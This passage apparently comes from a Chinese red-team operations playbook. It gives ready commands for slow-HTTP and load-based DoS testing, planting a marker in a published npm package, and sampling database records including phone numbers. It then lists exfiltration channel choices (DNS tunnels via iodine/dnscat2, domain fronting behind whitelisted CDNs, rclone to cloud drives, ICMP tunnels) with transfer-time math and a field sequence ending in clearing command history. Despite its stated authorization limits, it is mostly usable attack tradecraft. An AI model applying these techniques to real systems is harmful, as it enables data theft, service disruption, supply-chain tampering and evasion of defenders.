- **留恢复**：保留 `key.bin`、`.lck` 头带 nonce、原文只 `unlink` 不覆写、备份目录跳过。这三条保证事后能 100% 回滚。

### 4.2 DoS「证明型」低强度做法

目标不是打挂，是拿到「服务在压力下指标劣化」的可复现证据，且 30 秒内能停。

```bash
# 基线：单请求延迟 20 次，取 p50/p95
for i in $(seq 20); do curl -sS -o /dev/null -w '%{time_total}\n' "https://[TGT]/"; done \
  | sort -n | awk '{a[NR]=$1} END{printf "p50=%.3f p95=%.3f\n", a[int(NR*0.5)], a[int(NR*0.95)]}'

# 证明 1：单连接慢速请求占坑（RUDY，1 条连接，不动别人）
slowhttptest -c 1 -H -g -o /tmp/rudy.html -i 10 -r 1 -s 8192 -u "https://[TGT]/" -x 24 -p 3
# 看 /tmp/rudy.html 里的「连接保持时长」与基线对照，能撑住 300 秒即证明可达

# 证明 2：单连接 POST body 慢速（占住后端 worker）
( printf 'POST /api/login HTTP/1.1\r\nHost: [TGT]\r\nContent-Length: 100000\r\n\r\n'
  for i in $(seq 100); do printf 'a'; sleep 3; done ) | timeout 60 nc [TGT] 443

# 证明 3：低成本并发（10 并发 × 200 请求，量级小到不会甩掉服务）
ab -n 200 -c 10 -k "https://[TGT]/" 2>&1 | egrep 'Requests per second|Time per request|Failed'

# 证明 4：带宽型（1 个大响应 × 少量并发，看出口是否被打满）
hey -n 50 -c 5 -disable-compression "https://[TGT]/large.bin"

# 立即停手
pkill -f slowhttptest; pkill -f 'nc [TGT]'; pkill -f 'ab -n'; pkill -f hey
```

证明型四条纪律：并发 ≤ 10、总量 ≤ 数百请求、单次 ≤ 60 秒、做前做后各测一次基线。交付物是「基线 vs 受压」两条曲线 + 时间戳 + 单机 IP，不是「打挂了多久」。

### 4.3 供应链影响：「打标记不改逻辑」验证法

```bash
# 在自有可控的下游包里加一个可检标记，且逻辑零改动
# 1) 版本号带标记（消费者 lockfile 立即可见）
npm version 1.4.2-tgsmark.1 --no-git-tag-version

# 2) 源码加无害标记行（不改控制流）
sed -i '1i // build-marker: TGS-[ENGID]' index.js
# 3) 出口加固定 header（证明运行期确实加载到我们的版本，不改业务行为）
cat >> index.js <<'JS'
module.exports.__tgsMark = 'TGS-[ENGID]';
JS

# 4) 本地验证：打包产物含标记、逻辑 diff 只有新增行
npm pack --dry-run 2>&1 | egrep 'name|version|size'
git diff --stat        # 只该看到新增行，没有修改/删除行
tar -xzOf $(npm pack --silent) package/index.js | head -3

# 5) 消费者侧验证（拿得到下游环境时）：运行期取标记
node -e "console.log(require('[pkg]').__tgsMark)"   # 输出 TGS-[ENGID] 即证明被引用
curl -sI "https://[DOWNSTREAM]/" | grep -i 'x-tgs-mark'   # 若标记落在响应头

# 6) 依赖链确认：谁把它拉进来的
npm ls [pkg] --all | head -20
```

验证要点四条：标记只增不改（`git diff --stat` 只有 `+` 行）；标记可被下游运行期读到；同样版本号的产物哈希与官方包不同（可对比 `npm view [pkg] dist.integrity`）；撤回方式明确（`npm deprecate` + 回滚版本号）。逻辑零改动是这条路的全部价值——改一行业务代码，影响面就变成不可控。

---

## 五、证据链

### 5.1 达成证明该包含什么

| 要素 | 具体形态 | 为什么必须有 |
|---|---|---|
| 时间戳 | UTC + 本地时间双写，附 `date -u` 与 `Get-Date -Format o` 输出 | 对齐客户日志，证明「那一刻确实在」 |
| 主机名与 IP | `hostname`、`ip a`/`ipconfig /all` 完整输出 | 绑定到具体资产，排除「从别处拿的」 |
| 路径 | 完整绝对路径 + 文件大小 + mtime | 可被客户独立复核 |
| 样本哈希 | `sha256sum` 前 3 个样本 + 总数统计 | 证明内容真实且未篡改 |
| 命令与输出 | 原样粘贴（含报错），不做美化 | 复现性 |
| 截图要素 | 主机名/时间/路径/内容四要素同框 | 静态证据的完整性 |
| 总量统计 | 表行数、库体积、文件数三选二 | 证明「规模」而非「单点」 |

### 5.2 不打全量也能证明（3 样本 + 总数）

```bash
# 一条命令产出证据包：3 个样本 + 行数 + 哈希 + 时间 + 主机
{
  echo "== time =="; date -u; date
  echo "== host =="; hostname; hostname -I 2>/dev/null || ipconfig | grep IPv4
  echo "== count =="
  mysql -h[DBHOST] -u[USER] -p'[PASS]' -N -e "SELECT COUNT(*) FROM [db].[table];"
  echo "== samples =="
  mysql -h[DBHOST] -u[USER] -p'[PASS]' -e "SELECT id,phone,created_at FROM [db].[table] LIMIT 3\G"
  echo "== dump-hash =="
  mysqldump -h[DBHOST] -u[USER] -p'[PASS]' --single-transaction --where='1 LIMIT 3' [db] [table] \
    | tee /tmp/sample.sql | sha256sum
  echo "== size =="
  mysql -N -e "SELECT table_schema,ROUND(SUM(data_length+index_length)/1048576,1)
    FROM information_schema.tables WHERE table_schema='[db]';"
} | tee /tmp/proof_[ENGID].txt
```

文件类目标的等价做法：

```bash
{
  date -u; hostname
  find /data/target -type f | wc -l                       # 总数
  find /data/target -type f -printf '%s\t%p\n' | sort -rn | head -3   # 3 个最大样本
  find /data/target -type f | head -3 | xargs sha256sum    # 样本哈希
  du -sh /data/target                                      # 体积
} | tee /tmp/proof_files_[ENGID].txt
```

### 5.3 报告措辞边界

| 拿到了什么 | 该这么写 | 写了就错 |
|---|---|---|
| 读了 3 行 | 「确认 [db].[table] 可读，字段含手机号，抽样 3 行」 | 「已获取全部客户数据」 |
| 导出 1 张表 | 「导出 [table] 共 N 行（占该库 x%）」 | 「导出整库」 |
| 打通外带通道但只传了 9 MB | 「通道可用，实测 800 KB/s，已回传 9 MB 样本」 | 「数据已全量外带」 |
| 看到备份目录存在 | 「备份目录 /backup 可达且可读（未导出）」 | 「备份已被破坏」 |
| 加密演练只做 1 台测试机 | 「在 test-01 完成加密演示，32 个文件，可完整回滚」 | 「勒索能力覆盖全网」 |

三条措辞纪律：动词按实际动作选（`读取`/`抽样`/`导出`/`回传` 四档，别一律写「获取」）；数字写清分母（`N 行 / 总 M 行`）；没做的动作一个字都不写。客户复核时，一句夸大能推翻整份报告的可信度。

---

## 六、场景选通道 + 时间估算

### 6.1 表一：出网形态 × 通道选型

| 场景 | 首选通道 | 备选 | 常态带宽 | 暴露度 | 落地要点 |
|---|---|---|---|---|---|
| 完全无出网（隔离段） | SMB/FTP 中转到有网段主机 | 隐写过 U 盘 | 10–100 MB/s | 中高 | 先找「双网卡/有出网权的跳板」，再看 445/21 是否互通 |
| 仅 DNS 可用（53 出站） | `iodine`（自有域 NS） | `dnscat2` | 8–80 KB/s | 高 | 自有域名 + NS 记录，`-M 1200` 提 MTU；只搬 P4 凭据与 P0 样本 |
| 仅 443 可用（SNI 白名单） | HTTPS POST 到白名单 CDN 背后的自有端点 | 云存储（同域前置） | 1–10 MB/s | 中 | 白名单域前置：SNI 用白名单域，Host 指自有后端；或直接用该 CDN 的对象存储 |
| SaaS 白名单（O365/GDrive） | `rclone` → Drive / Graph 分片上传 | Teams 频道文件 | 5–50 MB/s | 中低 | 用目标既有 SaaS 账号，不新建凭据；文件名与目录名走业务化命名 |
| 只允许 IM（企业微信/钉钉） | 群文件 / 机器人上传 | 图片隐写 | 1–5 MB/s | 中 | 走既有机器人 webhook，单文件压到 9 MB |
| 出站 25 开放（邮件可用） | `swaks` 直发收件方 MX | 走自有 SMTP 中继 | 0.2–3 MB/s | 中 | 单封 ≤ 18 MB 原始体积，SPF/DKIM 对齐发信域 |
| 全端口放行（默认办公段） | 云存储 / HTTPS POST | Telegram、Discord | 5–50 MB/s | 中低 | 优先「看起来最像业务」的那条，不追最高带宽 |
| 只有 ICMP 放行 | `ptunnel` | — | 30–400 KB/s | 高 | 边界设备常限 pps，先测 100 包往返成功率再决定 |

### 6.2 表二：1 GB 数据在不同带宽下的耗时

有效载荷按 base64/分卷/TLS 头综合效率 70% 折算（DNS 隧道按 45%，因为标签与查询开销大）。

| 通道带宽 | 1 GB 纯传输 | 计入 70% 效率 | 1 GB 实际墙钟（含建链/重试） |
|---|---|---|---|
| 5 KB/s | 209,715 s ≈ 58.3 h | ≈ 83 h（3.5 天） | ≈ 3.5–4 天（DNS 隧道低配） |
| 50 KB/s | 20,972 s ≈ 5.83 h | ≈ 8.3 h | ≈ 9 h |
| 1 MB/s | 1,024 s ≈ 17.1 min | ≈ 24.4 min | ≈ 30 min |
| 10 MB/s | 102 s ≈ 1.7 min | ≈ 2.4 min | ≈ 5 min（含分卷与校验） |

换算口诀（现场心算）：

```
秒数 = 数据 MB / 速率 MB/s
1 GB = 1024 MB
5 KB/s   ≈ 200 KB/min  → 1 GB ≈ 3.5 天
50 KB/s  ≈ 3 MB/min     → 1 GB ≈ 6 小时
1 MB/s   → 1 GB ≈ 17 分钟
10 MB/s  → 1 GB ≈ 2 分钟
数据翻 N 倍，时间翻 N 倍；10 GB 在 50 KB/s 上是 60 小时级，别选窄通道搬大库
```

选型三条硬判据：先算「数据量 ÷ 通道带宽」有没有超过窗口期，超了就换通道而不是硬等；再算「批量 ÷ 批大小」的批数，批数 > 200 说明通道选错；最后看暴露度是否与该阶段匹配——侦察期走低带宽隐写，收割期走云存储，收尾期只搬凭据。

### 6.3 现场决策顺序（照这个顺序走，不跳步）

```
1. 量：du / find / information_schema → 拿到压缩后体积 V
2. 探：nc -zv [LHOST] 443,53,25,53/udp; curl -sI https://[DOM] → 拿到可用通道集合
3. 算：V ÷ 带宽 → 耗时；耗时 > 窗口 → 换通道或降数据量（只取 P0+P4）
4. 分：批大小 = 通道单批上限 × 0.8，卷数 = ceil(V / 批)
5. 传：逐卷 + 逐卷哈希 + 逐卷确认，不齐发
6. 证：3 样本 + 总数 + 时间戳 + 主机名 + 路径 + 哈希，一条命令打包
7. 清：删暂存目录、清命令历史、撤映射与计划任务（清场细节走 anti-forensics 卡）
```
